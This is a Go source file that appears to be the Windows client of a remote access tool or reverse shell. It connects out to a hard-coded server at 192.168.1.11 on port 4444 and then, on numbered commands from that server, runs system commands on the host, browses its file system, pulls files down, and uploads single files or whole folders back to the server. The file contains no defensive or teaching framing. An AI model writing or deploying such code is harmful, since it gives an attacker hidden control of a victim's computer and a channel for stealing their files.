package main

import (
	"bufio"
	"dd/core/Download"
	"dd/core/ExecuteSysCommandsWin"
	"dd/core/Move"
	"dd/core/handleConnection"
	"dd/core/upload"
	"fmt"
	"log"
	"strings"
)

func DisplayError(err error){
	if err != nil{
		fmt.Println(err)
	}
}

//windows machine
func main() {

	ServerIP := "192.168.1.11"
	Port := "4444"
	
	connection, err := handleConnection.ConWithServer(ServerIP, Port)
	if err != nil{
		log.Fatal(err)
	}

	defer connection.Close()
	fmt.Println("[+] Connection is established with", connection.RemoteAddr().String())
 // 109 exe
	reader := bufio.NewReader(connection)

	loopControl  := true

	for loopControl{
		user_input_raw, err := reader.ReadSlice('\n')
		if err != nil{
			fmt.Println(err)
			continue
		}

		user_input := strings.TrimSuffix(string(user_input_raw), "\n")

		switch{
		case user_input == "1":
			fmt.Println("[+] Executing commands on win")
			err := ExecuteSysCommandsWin.ExecuteCommandWindows(connection)
			DisplayError(err)
			
		case user_input == "2":
			fmt.Println("[+] File sys navigation")
		err = Move.NavigateFS(connection) 
			DisplayError(err)
		
		
		case user_input == "3":
			fmt.Println("[+] DL file from the server")
			err = Download.ReadFileCountent(connection)
			DisplayError(err)


		case user_input =="4":
		fmt.Println("[+] Upload 2 server(file)")
		err = upload.Up2theServ(connection)
		DisplayError(err)

		case user_input =="5":
		fmt.Println("[+] Upload2Serv(folder)")
		err = upload.UpFolder2Serv(connection)
		DisplayError(err)


		case user_input == "99":
			fmt.Println("[-] Exiting the win program")
			loopControl = false

	

		default:
			fmt.Println("[-] Invalind input.")

		}
	}

	
}